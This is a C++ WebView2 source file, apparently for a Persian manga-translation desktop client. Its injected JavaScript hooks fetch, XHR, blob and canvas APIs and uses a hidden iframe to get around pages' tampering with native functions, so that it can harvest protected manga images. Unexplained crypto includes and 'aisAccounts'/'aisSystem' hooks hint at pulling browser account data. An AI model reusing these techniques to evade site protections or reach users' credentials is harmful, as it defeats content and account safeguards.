#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <objbase.h>
#include <oleauto.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <stdio.h>
#include <cmath>
#include <cstring>
#include <cstdint>
#include <map>
#include <set>
#include <string>
#include <vector>
#include "WebView2.h"
#ifdef _WIN64
#include "abe_helper_bytes.h"
#endif

// BSTRها (SysAllocStringByteLen و…) در oleaut32 هستند — لینکرِ
// MSVC خودش این را میگیرد؛ خطِ لینکِ CI هم صریح دارد.
#if defined(_MSC_VER)
#pragma comment(lib, "oleaut32.lib")
#endif

static const WCHAR APP_URL[] =
    L"https://amirwolf512-manga-autotranslate.hf.space/";
static const WCHAR BROWSER_HOME[] = L"https://www.google.com";
static const WCHAR MT_AIS_URL[] = L"https://aistudio.google.com/";
static const WCHAR APP_TITLE[] =
    L"\u0645\u0627\u0646\u06AF\u0627 \u06A9\u0644\u0648\u062F";

#define ID_BTN_GO      101
#define ID_BTN_BACK    102
#define ID_BTN_FWD     103
#define ID_BTN_EXTRACT 104
#define ID_BTN_CLOSE   105
#define ID_EDIT_URL    106
#define ID_LBL_STATUS  107
#define ID_BTN_GLOBE   108
#define ID_BTN_WV2DL   109
#define ID_BTN_SYSBR   110
#define ID_BTN_RETRY   111
#define ID_MITEM_LINK  201
#define ID_MITEM_DL    202

#define WM_APP_CREATCTL (WM_APP + 1)
#define WM_APP_BRREADY  (WM_APP + 2)
#define WM_APP_MENU_SHOW  (WM_APP + 3)
#define WM_APP_DO_EXTRACT (WM_APP + 4)
#define WM_APP_FILL_DONE  (WM_APP + 5)
#define WM_APP_NAV_FILL   (WM_APP + 6)
#define WM_APP_DL_STEP    (WM_APP + 7)
#define WM_APP_UP_START   (WM_APP + 8)
#define WM_APP_UP_POLL    (WM_APP + 9)
#define WM_APP_UP_FINISH  (WM_APP + 10)
#define WM_APP_DL_FAIL    (WM_APP + 11)
#define WM_APP_DL_EMPTY   (WM_APP + 12)
#define WM_APP_SHOW_FOLDERS (WM_APP + 13)
#define WM_APP_AIS_REPLY  (WM_APP + 14)

#define BR_BAR_H     52
#define PROG_H        3
#define FAB_SIZE    52

#define TIMER_PROGRESS 1
#define TIMER_RECOUNT  2
#define TIMER_SMOKE_BR 3
#define TIMER_READER   4
#define TIMER_UP_POLL  5

static HWND g_hwnd = NULL;
static HWND g_hwndBr = NULL;
static HINSTANCE g_hInst = NULL;

static ICoreWebView2Environment *g_env = NULL;
static ICoreWebView2Controller *g_appCtl = NULL;
static ICoreWebView2 *g_webApp = NULL;
static ICoreWebView2Controller *g_brCtl = NULL;
static ICoreWebView2 *g_webBr = NULL;
static BOOL g_brPending = FALSE;
static BOOL g_aisLoginPending = FALSE;
static CRITICAL_SECTION g_aisCs;
static CRITICAL_SECTION g_ncryptCs;
static volatile LONG g_aisScanning = 0;
static std::wstring g_aisReplyB64;
static BOOL g_smokeBrowser = FALSE;
static std::wstring g_brTarget;
static std::wstring g_fillUrl;
static int g_fillCount = 0;
static std::wstring g_lastSite;

static HWND g_editUrl = NULL;
static HWND g_btnGo = NULL;
static HWND g_btnBack = NULL;
static HWND g_btnFwd = NULL;
static HWND g_btnExtract = NULL;
static HWND g_lblStatus = NULL;
static HWND g_hwndMenu = NULL;
static HWND g_btnGlobe = NULL;
static HFONT g_font = NULL;
static HFONT g_fontBold = NULL;
static HFONT g_fontFail = NULL;
static HWND g_lblFailTitle = NULL;
static HWND g_lblFailBody = NULL;
static HWND g_btnWv2Dl = NULL;
static HWND g_btnSysBr = NULL;
static HWND g_btnRetry = NULL;
static BOOL g_failMode = FALSE;
static BOOL g_readerMode = FALSE;
static BOOL g_overlayHidden = FALSE;
static std::wstring g_sitePendingUrl;
static BOOL g_recording = FALSE;
static std::vector<std::wstring> g_recNet;
static std::set<std::wstring> g_recNetSeen;
static std::vector<std::wstring> g_foundStore;
static std::vector<std::wstring> g_domOrder;
static std::set<std::wstring> g_foundSeen;
static std::vector<std::wstring> g_selUrls;
static int g_netShown = -1;
static std::vector<std::wstring> g_dlUrls;
static std::vector<std::wstring> g_dlData;
static std::map<int, std::wstring> g_dlChunkBuf;
static int g_dlSlotIdx[3] = {-1, -1, -1};
static size_t g_dlNext = 0;
static int g_dlDone = 0;
static int g_dlOk = 0;
static int g_dlBad = 0;
static int g_upPolls = 0;
static int g_upFired = 0;
static int g_upNextIdx = 0;
static BOOL g_upFinishing = FALSE;
static HBRUSH g_barBrush = NULL;
static HBRUSH g_urlBrush = NULL;
static HBRUSH g_brBarBrush = NULL;
static RECT g_urlRing = {0, 0, 0, 0};

static int g_progress = 0;
static BOOL g_loading = FALSE;
static int g_doneTicks = 0;

static const COLORREF CLR_BAR    = RGB(16, 19, 27);
static const COLORREF CLR_URLBG  = RGB(26, 31, 43);
static const COLORREF CLR_URLBR  = RGB(39, 48, 67);
static const COLORREF CLR_TXT    = RGB(231, 235, 243);
static const COLORREF CLR_MUT    = RGB(138, 147, 168);
static const COLORREF CLR_BTN    = RGB(32, 38, 51);
static const COLORREF CLR_BTN_DN = RGB(45, 54, 73);
static const COLORREF CLR_ACC    = RGB(232, 89, 12);
static const COLORREF CLR_ACC_DN = RGB(160, 60, 8);
static const COLORREF CLR_FAB    = RGB(31, 36, 49);
static const COLORREF CLR_FAB_DN = RGB(45, 52, 70);
static const COLORREF CLR_BRBAR  = RGB(13, 13, 16);
static const COLORREF CLR_BRBRD  = RGB(31, 31, 36);
static const COLORREF CLR_NAV    = RGB(45, 54, 73);
static const COLORREF CLR_NAV_DN = RGB(60, 72, 97);
static const COLORREF CLR_EXTR   = RGB(228, 60, 47);
static const COLORREF CLR_EXTR_DN = RGB(178, 42, 33);
static const COLORREF CLR_CNT    = RGB(151, 148, 140);

#include "chapters.h"
static const wchar_t *MT_DOC_START_JS =
L"(function(){try{"
L"var W=window;if(W.__mtDocHook)return;W.__mtDocHook=1;"
L"try{W.__mtWv2=(W.chrome&&W.chrome.webview)||null}catch(e){}"
L"try{if(!W.__mtNat){"
L"var _isN=function(fn){try{return typeof fn==='function'&&String(fn).indexOf('[native code]')>=0}catch(e){return false}};"
L"W.__mtNat={"
L"co:_isN(URL.createObjectURL)?URL.createObjectURL.bind(URL):null,"
L"rev:_isN(URL.revokeObjectURL)?URL.revokeObjectURL.bind(URL):function(){},"
L"td:_isN(HTMLCanvasElement.prototype.toDataURL)?HTMLCanvasElement.prototype.toDataURL:null,"
L"tb:_isN(HTMLCanvasElement.prototype.toBlob)?HTMLCanvasElement.prototype.toBlob:null,"
L"gid:_isN(CanvasRenderingContext2D.prototype.getImageData)?CanvasRenderingContext2D.prototype.getImageData:null,"
L"di:_isN(CanvasRenderingContext2D.prototype.drawImage)?CanvasRenderingContext2D.prototype.drawImage:null"
L"}}}catch(e){}"
L"if(!W.__MT_BLOBS)W.__MT_BLOBS={};"
L"if(!W.__MT_BLOB_ORDER)W.__MT_BLOB_ORDER=[];"
L"if(typeof W.__MT_BLOB_BYTES!=='number')W.__MT_BLOB_BYTES=0;"
L"if(!W.__MT_CV_URLS)W.__MT_CV_URLS=[];"
L"if(!W.__MT_CV_HASHES)W.__MT_CV_HASHES={};"
L"if(!W.__MT_NET_URLS){W.__MT_NET_URLS=[];W.__MT_NET_SEEN={}}"
L"function sniffU8(u8){"
L"if(!u8||u8.length<12)return '';"
L"if(u8[0]===0xFF&&u8[1]===0xD8&&u8[2]===0xFF)return 'image/jpeg';"
L"if(u8[0]===0x89&&u8[1]===0x50&&u8[2]===0x4E&&u8[3]===0x47)return 'image/png';"
L"if(u8[0]===0x52&&u8[1]===0x49&&u8[2]===0x46&&u8[8]===0x57&&u8[9]===0x45&&u8[10]===0x42&&u8[11]===0x50)return 'image/webp';"
L"if(u8[4]===0x66&&u8[5]===0x74&&u8[6]===0x79&&u8[7]===0x70){"
L"var br=String.fromCharCode(u8[8],u8[9],u8[10],u8[11]).toLowerCase();"
L"if(br==='avif'||br==='avis'||br==='heic'||br==='mif1')return 'image/'+(br.indexOf('he')===0?'heic':'avif')}"
L"if(u8[0]===0x42&&u8[1]===0x4D)return 'image/bmp';"
L"if(u8[0]===0x00&&u8[1]===0x00&&u8[2]===0x00&&u8[3]===0x0C&&u8[8]===0x6A&&u8[9]===0x50)return 'image/jp2';"
L"return ''}"
L"W.__mtFixBlob=W.__mtFixBlob||function(b){return new Promise(function(res){try{"
L"if(!b){res(null);return}"
L"var tp=String(b.type||'').trim();"
L"if(tp.indexOf('image/')===0){res(b);return}"
L"if(b.slice&&b.arrayBuffer){b.slice(0,16).arrayBuffer().then(function(ab){"
L"var m=sniffU8(new Uint8Array(ab));res(m?new Blob([b],{type:m}):b)"
L"}).catch(function(){res(b)});return}"
L"res(b)}catch(e){res(b)}})};"
L"function regBlob(k0,b){try{"
L"if(!k0||!b)return;"
L"var ex=W.__MT_BLOBS[k0];if(ex&&ex!==1)return;"
L"if(!ex)W.__MT_BLOB_ORDER.push(k0);"
L"W.__MT_BLOBS[k0]=b;W.__MT_BLOB_BYTES+=(b.size||0);W.__mtCoSeen=1;"
L"while(W.__MT_BLOB_BYTES>240000000&&W.__MT_BLOB_ORDER.length>1){"
L"var oldK=W.__MT_BLOB_ORDER.shift();var oldB=W.__MT_BLOBS[oldK];"
L"if(oldB&&oldB.size)W.__MT_BLOB_BYTES-=oldB.size;"
L"try{delete W.__MT_BLOBS[oldK]}catch(e3){}"
L"}}catch(e){}}"
L"W.__mtRegBlob=regBlob;"
L"try{if(!W.__mtCO){W.__mtCO=1;"
L"var _co=(W.__mtNat&&W.__mtNat.co)||URL.createObjectURL.bind(URL);"
L"W.__mtOrigCO=_co;"
L"URL.createObjectURL=function(b){"
L"var u='';try{u=_co(b)}catch(e){return _co.apply(URL,arguments)}"
L"try{if(u&&String(u).indexOf('blob:')===0&&b&&(typeof Blob!=='undefined')&&b instanceof Blob&&(b.size||0)>12000){"
L"var tp=String(b.type||'').trim(),k0=String(u).split('#')[0];"
L"if(/^image\\//i.test(tp)&&!/^image\\/gif/i.test(tp)){regBlob(k0,b)}"
L"else if(!tp||/^(?:application|binary)\\/octet-stream$/i.test(tp)){"
L"W.__mtFixBlob(b).then(function(tb){if(tb&&/^image\\//i.test(String(tb.type||'')))regBlob(k0,tb)})}"
L"}}catch(e2){}return u};}}catch(e){}"
L"function pushEarlyNet(u){try{"
L"if(!u)return;var s=String(u).split('#')[0];if(!/^https?:/i.test(s))return;"
L"if(!W.__MT_NET_SEEN[s]){W.__MT_NET_SEEN[s]=1;W.__MT_NET_URLS.push(s);"
L"if(W.__MT_NET_URLS.length>600){var old=W.__MT_NET_URLS.shift();try{delete W.__MT_NET_SEEN[old]}catch(e){}}}"
L"if(W.__mtWv2&&W.__mtWv2.postMessage)W.__mtWv2.postMessage('MTIMG '+s)"
L"}catch(e){}}"
L"try{var _f=W.fetch;if(typeof _f==='function'&&!W.__mtFH){W.__mtFH=1;"
L"W.fetch=function(){var p=_f.apply(this,arguments);try{"
L"var a0=arguments[0],u0='';if(a0){if(typeof a0==='string')u0=a0;else if(a0.url)u0=String(a0.url)}"
L"p.then(function(r){try{var ct=(r.headers&&r.headers.get('content-type'))||'';"
L"if(/^image\\//i.test(String(ct).trim())&&!/^image\\/gif/i.test(String(ct).trim()))pushEarlyNet(r.url||u0)}catch(e){}}).catch(function(){})"
L"}catch(e){}return p};}}catch(e){}"
L"try{var _o=XMLHttpRequest.prototype.open,_s=XMLHttpRequest.prototype.send;"
L"if(!W.__mtXH){W.__mtXH=1;"
L"XMLHttpRequest.prototype.open=function(m,u){try{this.__mtU=String(u||'')}catch(e){}return _o.apply(this,arguments)};"
L"XMLHttpRequest.prototype.send=function(){try{var x=this;"
L"x.addEventListener('loadend',function(){try{var ct='';try{ct=x.getResponseHeader('content-type')||''}catch(e){}"
L"var ru='';try{ru=x.responseURL||x.__mtU||''}catch(e){}"
L"if(/^image\\//i.test(String(ct).trim())&&!/^image\\/gif/i.test(String(ct).trim()))pushEarlyNet(ru)}catch(e){}})}catch(e){}"
L"return _s.apply(this,arguments)};}}catch(e){}"
L"}catch(e){}})()";

static const wchar_t *MT_COLLECT_JS =
L"(function(){"
L"var W=window;"
L"try{"
L"if(/(^|\\.)mangaplus\\.shueisha\\.co\\.jp$/i.test(location.host)&&location.pathname.indexOf('/viewer/')===0)return [location.href];"
L"}catch(e){}"
L"if(!W.__MT_BLOBS)W.__MT_BLOBS={};"
L"if(!W.__MT_BLOB_ORDER)W.__MT_BLOB_ORDER=[];"
L"if(!W.__MT_CV_URLS)W.__MT_CV_URLS=[];"
L"if(!W.__MT_CV_HASHES)W.__MT_CV_HASHES={};"
L"W.__mtClean=W.__mtClean||function(){try{if(W.__mtCleanW&&W.__mtCleanW.HTMLCanvasElement)return W.__mtCleanW}catch(e){}try{var par=document.head||document.documentElement||document.body;if(!par)return null;var ifr=document.createElement('iframe');ifr.style.cssText='position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;opacity:0;pointer-events:none';ifr.setAttribute('aria-hidden','true');par.appendChild(ifr);if(ifr.contentWindow&&ifr.contentWindow.HTMLCanvasElement){W.__mtCleanW=ifr.contentWindow;return W.__mtCleanW}ifr.remove()}catch(e){}return null};"
L"function cleanCreateUrl(b){try{if(W.__mtNat&&W.__mtNat.co){var u0=W.__mtNat.co(b);if(u0&&String(u0).indexOf('blob:')===0)return u0}}catch(e){}try{if(URL.createObjectURL&&URL.createObjectURL.toString().indexOf('[native code]')>=0){var u1=URL.createObjectURL(b);if(u1&&String(u1).indexOf('blob:')===0)return u1}}catch(e){}try{var cw=W.__mtClean();if(cw&&cw.URL&&cw.URL.createObjectURL){var u2=cw.URL.createObjectURL(b);if(u2&&String(u2).indexOf('blob:')===0)return u2}}catch(e){}return ''}"
L"function cleanToData(cv,m,q){try{if(W.__mtNat&&W.__mtNat.td){var d0=W.__mtNat.td.call(cv,m||'image/jpeg',q||0.93);if(d0&&String(d0).indexOf('data:image/')===0)return d0}}catch(e){}try{var cw=W.__mtClean();if(cw&&cw.HTMLCanvasElement){var d1=cw.HTMLCanvasElement.prototype.toDataURL.call(cv,m||'image/jpeg',q||0.93);if(d1&&String(d1).indexOf('data:image/')===0)return d1}}catch(e){}try{var d2=cv.toDataURL(m||'image/jpeg',q||0.93);return(d2&&String(d2).indexOf('data:image/')===0)?d2:''}catch(e){}return ''}"
L"function cleanDraw(ctx){var a=Array.prototype.slice.call(arguments,1);try{if(W.__mtNat&&W.__mtNat.di)return W.__mtNat.di.apply(ctx,a)}catch(e){}try{var cw=W.__mtClean();if(cw&&cw.CanvasRenderingContext2D)return cw.CanvasRenderingContext2D.prototype.drawImage.apply(ctx,a)}catch(e){}return ctx.drawImage.apply(ctx,a)}"
L"function cleanGetImgData(ctx,sx,sy,sw,sh){try{if(W.__mtNat&&W.__mtNat.gid)return W.__mtNat.gid.call(ctx,sx,sy,sw,sh)}catch(e){}try{var cw=W.__mtClean();if(cw&&cw.CanvasRenderingContext2D)return cw.CanvasRenderingContext2D.prototype.getImageData.call(ctx,sx,sy,sw,sh)}catch(e){}return ctx.getImageData(sx,sy,sw,sh)}"
L"function holdBlob(k,b){try{if(!k||!b)return;var ex=W.__MT_BLOBS[k];if(ex&&ex!==1)return;if(!ex)W.__MT_BLOB_ORDER.push(k);W.__MT_BLOBS[k]=b}catch(e){}}"
L"function capb(u){try{if(!u)return;u=String(u).trim();if(u.indexOf('blob:')!==0)return;var k=u.split('#')[0];if(W.__MT_BLOBS[k])return;W.__MT_BLOBS[k]=1;fetch(u).then(function(r){return r.ok?r.blob():null}).then(function(b){if(!b){try{delete W.__MT_BLOBS[k]}catch(e){}return}if(W.__mtFixBlob)W.__mtFixBlob(b).then(function(tb){W.__MT_BLOBS[k]=tb||b});else W.__MT_BLOBS[k]=b}).catch(function(){try{delete W.__MT_BLOBS[k]}catch(e){}})}catch(e){}}"
L"function abs(u){try{var a=document.createElement('a');a.href=u;return a.href}catch(e){return null}}"
L"function qsz(u){"
L"var m=String(u).match(/[?&](?:type|size|w|h|width|height)=(f?)(\\d{1,4})(?:[_x](\\d{1,4}))?/i);"
L"if(!m)return 0;"
L"var a=parseInt(m[2],10)||0;"
L"var b=parseInt(m[3]||'0',10)||0;"
L"if(a>0&&b>0)return Math.max(a,b);"
L"if(m[1]&&a>0)return a;"
L"return 0}"
L"function junk(u){"
L"if(!u)return 1;"
L"if(u.indexOf('data:')===0)return 1;"
L"if(u.indexOf('blob:')===0)return 0;"
L"if(!/^https?:/i.test(u))return 1;"
L"var b=String(u).split(/[?#]/)[0];"
L"if(/\\.(svg|ico|gif)$/i.test(b))return 1;"
L"if(/[-_]\\d{2,4}x\\d{2,4}\\.(jpe?g|png|webp)$/i.test(b))return 1;"
L"var q=qsz(u);"
L"if(q>0&&q<=400)return 1;"
L"if(/(logo|icon|avatar|banner|sprite|favicon|badge|flag|button|emoji|thumb(nail)?s?|placeholder|blank|spacer|transparen|loading|spinner|pixel|profile|rating|share|follow|comment|credits)/i.test(b))return 1;"
L"if(/(?:^|[^a-z0-9])ads?[._\\/-]/i.test(b))return 1;"
L"return 0}"
L"var seen={},picked=[];"
L"function add(u){"
L"try{"
L"if(!u)return;"
L"u=String(u).trim();"
L"if(u.indexOf('blob:')===0){"
L"var kb=u.split('#')[0];"
L"if(Object.prototype.hasOwnProperty.call(seen,kb))return;"
L"seen[kb]=1;picked.push(u);capb(u);return}"
L"u=abs(u);"
L"if(!u)return;"
L"if(junk(u))return;"
L"try{if(u===location.href)return}catch(e){}"
L"var k=keyOf(u);"
L"if(Object.prototype.hasOwnProperty.call(seen,k))return;"
L"seen[k]=1;picked.push(u)"
L"}catch(e){}}"
L"function domPass(){"
L"var els2=document.querySelectorAll('img,source,a[href],[style*=\"url(\"]');"
L"for(var i=0;i<els2.length;i++){"
L"var el=els2[i],tg=el.tagName;"
L"if(tg==='A'){"
L"try{var h=el.getAttribute('href')||'';"
L"if(/^https?:/i.test(h)&&/\\.(jpe?g|png|webp|avif|bmp)([?#]|$)/i.test(h))add(h)}catch(e){}"
L"continue}"
L"if(tg!=='IMG'&&tg!=='SOURCE'){"
L"try{var mm=String(el.getAttribute('style')||'').match(/url\\((['\"]?)([^'\")]+)\\1\\)/i);"
L"if(mm&&mm[2])add(mm[2])}catch(e){}"
L"continue}"
L"var ok=false,nw=0,nh=0;"
L"try{ok=!!el.complete&&el.naturalWidth>0;nw=el.naturalWidth||0;nh=el.naturalHeight||0}catch(e){}"
L"var u='';"
L"try{u=el.currentSrc||el.src||''}catch(e){}"
L"if(u&&u.indexOf('data:')===0)u='';"
L"if(u&&ok&&nw&&nh&&Math.max(nw,nh)<300)u='';"
L"if(u)add(u);"
L"var dts=['data-src','data-lazy-src','data-original','data-original-src','data-orig-src','data-lazy','data-url','data-image','data-echo','data-cfsrc','data-hi-res-src','data-full-src','data-full_image','data-large-src','data-file','data-path','data-actualsrc'];"
L"for(var j=0;j<dts.length;j++){"
L"try{var v=el.getAttribute(dts[j]);if(v&&v.length>4)add(v)}catch(e){}}"
L"try{var ss=el.getAttribute('srcset')||el.getAttribute('data-srcset');"
L"if(ss){var parts=ss.split(','),best='',bw=0;"
L"for(var k=0;k<parts.length;k++){"
L"var tk=parts[k].trim().split(/\\s+/);"
L"var u0=tk[0]||'';"
L"var w0=parseInt(String(tk[1]||'').replace(/[^0-9]/g,''),10)||0;"
L"if(u0&&w0>=bw){bw=w0;best=u0}}"
L"if(best)add(best)}}catch(e){}"
L"}"
L"}"
L"function resPass(){"
L"var rs=[];"
L"try{rs=performance.getEntriesByType('resource')}catch(e){}"
L"for(var i=0;i<rs.length;i++){"
L"var en=rs[i]||{};"
L"var t=String(en.initiatorType||'');"
L"if(t!=='img'&&t!=='css'&&t!=='link'&&t!=='other'&&t!=='svg'&&t!=='embed'&&t!=='fetch'&&t!=='xmlhttprequest')continue;"
L"var n=String(en.name||'');"
L"if(!n)continue;"
L"if(n.indexOf('blob:')===0){if(t==='img')add(n);continue}"
L"var b=n.split(/[?#]/)[0];"
L"var ext=/\\.(jpe?g|png|webp|avif|bmp|tiff?)$/i.test(b);"
L"if(!ext){"
L"if(/\\.(jpe?g|png|webp|avif|bmp|tiff?)([?#]|$)/i.test(n)){add(n);continue}"
L"if(t==='fetch'||t==='xmlhttprequest')continue;"
L"if(!/(^|\\/)(pages?|images?|img|media|manga|manhwa|webtoon|chapters?|episodes?|comic|uploads|wp-content|cdn)(\\/|[_\\-.]|$)/i.test(b))continue"
L"}"
L"add(n)"
L"}"
L"}"
L"function canvasPass(){"
L"try{if(W.__mtCoSeen&&(W.__MT_BLOB_ORDER||[]).length>0)return;"
L"var cvs=document.querySelectorAll('canvas');"
L"if(!W.__mtProbe){W.__mtProbe=document.createElement('canvas');W.__mtProbe.width=16;W.__mtProbe.height=16;W.__mtProbe.__mtInternal=1;W.__mtProbeCtx=W.__mtProbe.getContext('2d')}"
L"var pctx=W.__mtProbeCtx;"
L"for(var i=0;i<cvs.length;i++){"
L"var cv=cvs[i];if(!cv||cv.__mtInternal)continue;"
L"if(cv.closest&&(cv.closest('#mtFoldOv')||cv.closest('#mtFullOv')))continue;"
L"var w=cv.width|0,h=cv.height|0;if(w<250||h<250)continue;"
L"var fp='';try{if(pctx){pctx.clearRect(0,0,16,16);cleanDraw(pctx,cv,0,0,16,16);"
L"var d=cleanGetImgData(pctx,0,0,16,16).data,h1=2166136261>>>0,h2=5381>>>0,minL=255,maxL=0,nz=0;"
L"for(var j=0;j<d.length;j+=4){var r=d[j],g=d[j+1],b=d[j+2],a=d[j+3];if(a>10)nz++;var lum=(r*3+g*6+b)>>3;if(lum<minL)minL=lum;if(lum>maxL)maxL=lum;h1=Math.imul(h1^r^(g<<8)^(b<<16),16777619)>>>0;h2=(((h2<<5)+h2)^(r+g*3+b*7+a*11))>>>0}"
L"if(nz>=8&&(maxL-minL)>=6)fp=w+'x'+h+':'+h1.toString(36)+':'+h2.toString(36)}}catch(e){}"
L"if(!fp||W.__MT_CV_HASHES[fp])continue;"
L"var du='';try{du=cleanToData(cv,'image/jpeg',0.93)}catch(e){}"
L"if(!du||du.indexOf('data:image/')!==0)continue;"
L"var idx=du.indexOf(','),bin=atob(du.slice(idx+1)),u8=new Uint8Array(bin.length);"
L"for(var k=0;k<bin.length;k++)u8[k]=bin.charCodeAt(k);"
L"var bl=new Blob([u8],{type:'image/jpeg'});if(bl.size<4096)continue;"
L"var bu=cleanCreateUrl(bl);if(!bu)continue;"
L"W.__MT_CV_HASHES[fp]=1;holdBlob(bu.split('#')[0],bl);"
L"W.__MT_CV_URLS.push(bu);if(W.__MT_CV_URLS.length>260)W.__MT_CV_URLS.shift()}"
L"}catch(e){}}"
L"domPass();resPass();"
L"try{var nu=W.__MT_NET_URLS||[];for(var ni=0;ni<nu.length;ni++)add(nu[ni])}catch(e){}"
L"try{var bo=W.__MT_BLOB_ORDER||[];for(var bi=0;bi<bo.length;bi++){var bk0=bo[bi],bv0=W.__MT_BLOBS&&W.__MT_BLOBS[bk0];if(bv0&&bv0!==1&&(bv0.size||0)>12000)add(bk0)}}catch(e){}"
L"canvasPass();"
L"try{for(var ci=0;ci<W.__MT_CV_URLS.length;ci++)add(W.__MT_CV_URLS[ci])}catch(e){}"
L"if(picked.length)return picked;"
L"var all=[],good=[],idx=0;"
L"var els=document.querySelectorAll('img,source');"
L"for(var i=0;i<els.length;i++){"
L"var el=els[i];"
L"var cs=null;"
L"try{cs=el.currentSrc||el.src||null}catch(e){}"
L"var cands=[cs,el.getAttribute('data-src'),el.getAttribute('data-lazy-src'),el.getAttribute('data-original'),el.getAttribute('data-original-src'),el.getAttribute('data-orig-src'),el.getAttribute('data-lazy'),el.getAttribute('data-url'),el.getAttribute('data-image'),el.getAttribute('data-echo')];"
L"var ss=el.getAttribute('srcset')||el.getAttribute('data-srcset');"
L"if(ss){"
L"var parts=ss.split(','),best='',bw=0;"
L"for(var k=0;k<parts.length;k++){"
L"var tk=parts[k].trim().split(/\\s+/);"
L"var u0=tk[0]||'';"
L"var w0=parseInt(String(tk[1]||'').replace(/[^0-9]/g,''),10)||0;"
L"if(u0&&w0>=bw){bw=w0;best=u0}}"
L"if(best)cands.push(best)}"
L"if(el.tagName==='SOURCE'&&el.parentNode){"
L"var pe=el.parentNode.querySelector('img');"
L"if(pe&&pe.src)cands.push(pe.src)}"
L"var pick=null,pj=1;"
L"for(var j=0;j<cands.length;j++){"
L"var u=cands[j];"
L"if(!u)continue;"
L"u=abs(String(u).trim());"
L"if(!u||u.indexOf('data:')===0)continue;"
L"try{if(u===location.href)continue}catch(e){}"
L"if(!pick)pick=u;"
L"if(!junk(u)){pick=u;pj=0;break}"
L"}"
L"if(!pick)continue;"
L"var nw=0,nh=0;"
L"try{nw=el.naturalWidth||0;nh=el.naturalHeight||0}catch(e){}"
L"if(nw&&nh&&Math.max(nw,nh)<300)continue;"
L"all.push([pick,idx]);"
L"if(!pj)good.push([pick,idx]);"
L"idx++"
L"}"
L"function keyOf(u){"
L"var s=String(u);"
L"var b=s.split(/[?#]/)[0];"
L"if(!/\\.(jpe?g|png|webp|avif|bmp|tiff?)$/i.test(b))return s.split('#')[0];"
L"return b.replace(/[-_]\\d{2,4}x\\d{2,4}\\./i,'.')}"
L"function dedupe(list){"
L"var by={},order=[];"
L"for(var i=0;i<list.length;i++){"
L"var it=list[i],k=keyOf(it[0]);"
L"if(Object.prototype.hasOwnProperty.call(by,k)){"
L"var o=by[k];"
L"if(qsz(it[0])>qsz(o[0]))by[k]=it"
L"}else{by[k]=it;order.push(k)}}"
L"var out=[];"
L"for(var j=0;j<order.length;j++)out.push(by[order[j]][0]);"
L"return out}"
L"var res=dedupe(good);"
L"if(!res.length)res=dedupe(all);"
L"return res;"
L"})()";

static const wchar_t *MT_NET_HOOK_JS =
L"(function(){try{"
L"if(window.__mtNetHook)return;window.__mtNetHook=1;"
L"function post(u){try{"
L"if(!u)return;u=String(u);"
L"if(u.indexOf('data:')===0)return;"
L"if(!/^https?:/i.test(u))return;"
L"if(window.__mtWv2&&window.__mtWv2.postMessage)"
L"window.__mtWv2.postMessage('MTIMG '+u)"
L"}catch(e){}}"
L"var _f=window.fetch;"
L"if(typeof _f==='function'&&!window.__mtFH){"
L"window.__mtFH=1;"
L"window.fetch=function(){"
L"var p;try{p=_f.apply(this,arguments)}catch(e){throw e}"
L"try{"
L"var a0=arguments[0];var u0='';"
L"if(a0){if(typeof a0==='string')u0=a0;"
L"else if(a0.url)u0=String(a0.url)}"
L"p.then(function(r){try{"
L"var ct=(r.headers&&r.headers.get('content-type'))||'';"
L"if(/^image\\//i.test(String(ct).trim()))post(u0)"
L"}catch(e){}}).catch(function(){})"
L"}catch(e){}"
L"return p}}"
L"var _o=XMLHttpRequest.prototype.open,_s=XMLHttpRequest.prototype.send;"
L"XMLHttpRequest.prototype.open=function(m,u){"
L"try{this.__mtU=String(u||'')}catch(e){}"
L"return _o.apply(this,arguments)};"
L"XMLHttpRequest.prototype.send=function(){"
L"try{var x=this;"
L"x.addEventListener('loadend',function(){try{"
L"var ct='';try{ct=x.getResponseHeader('content-type')||''}catch(e){}"
L"var ru='';try{ru=x.responseURL||x.__mtU||''}catch(e){}"
L"if(/^image\\//i.test(String(ct).trim()))post(ru)"
L"}catch(e){}})}"
L"catch(e){}"
L"return _s.apply(this,arguments)}"
L"}catch(e){}})()";

static const wchar_t *MT_PRELOAD_JS =
L"(function(){try{var _a=window.alert;window.alert=function(m){"
L"try{var s=String(m);"
L"var f=s.match(/^__MT_FILLED__(\\d+)__MT_FILLED2__$/);"
L"if(f){_a(f[1]+' \\u0644\\u06cc\\u0646\\u06a9 \\u0639\\u06a9\\u0633 \\u062f\\u0631 \\u0641\\u06cc\\u0644\\u062f\\u0650 \\u0648\\u0631\\u0648\\u062f\\u06cc \\u0646\\u0634\\u0633\\u062a \\u2014 \\u00ab\\u0634\\u0631\\u0648\\u0639 \\u062a\\u0631\\u062c\\u0645\\u0647\\u00bb \\u0631\\u0627 \\u0628\\u0632\\u0646');return;}"
L"if(s==='__MT_NOLINKS__'){_a('\\u0639\\u06a9\\u0633\\u06cc \\u067e\\u06cc\\u062f\\u0627 \\u0646\\u0634\\u062f');return;}"
L"if(s==='__MT_COPIED__'){_a('\\u06a9\\u067e\\u06cc \\u0634\\u062f');return;}"
L"if(s==='__MT_COPY2__'){_a('\\u0644\\u06cc\\u0646\\u06a9\\u200c\\u0647\\u0627 \\u06a9\\u067e\\u06cc \\u0634\\u062f \\u2014 \\u062f\\u0631 \\u0641\\u06cc\\u0644\\u062f\\u0650 \\u0648\\u0631\\u0648\\u062f\\u06cc \\u0628\\u0686\\u0633\\u067e\\u0627\\u0646');return;}"
L"if(s==='__MT_NOURL__'){_a('\\u0627\\u0648\\u0644 \\u0622\\u062f\\u0631\\u0633 \\u0633\\u0627\\u06cc\\u062a \\u0645\\u0627\\u0646\\u0647\\u0648\\u0627 \\u0631\\u0627 \\u0628\\u0646\\u0648\\u06cc\\u0633');return;}"
L"}catch(e){}_a(m)};}catch(e){}})();";

static const wchar_t *MT_AIS_PRELOAD_JS =
L"try{window.MangaCloudAis={aisAccounts:function(){"
L"try{if(window.chrome&&window.chrome.webview){"
L"window.chrome.webview.postMessage('MTAIS_GET');}"
L"else{return window.__mtAisB64||''}}"
L"catch(e){}"
L"return window.__mtAisB64||''},"
L"aisSystem:function(){"
L"try{if(window.chrome&&window.chrome.webview){"
L"window.chrome.webview.postMessage('MTAIS_SYS')}}"
L"catch(e){}},"
L"aisLogin:function(){"
L"try{if(window.chrome&&window.chrome.webview){"
L"window.chrome.webview.postMessage('MTAIS_LOGIN')}}"
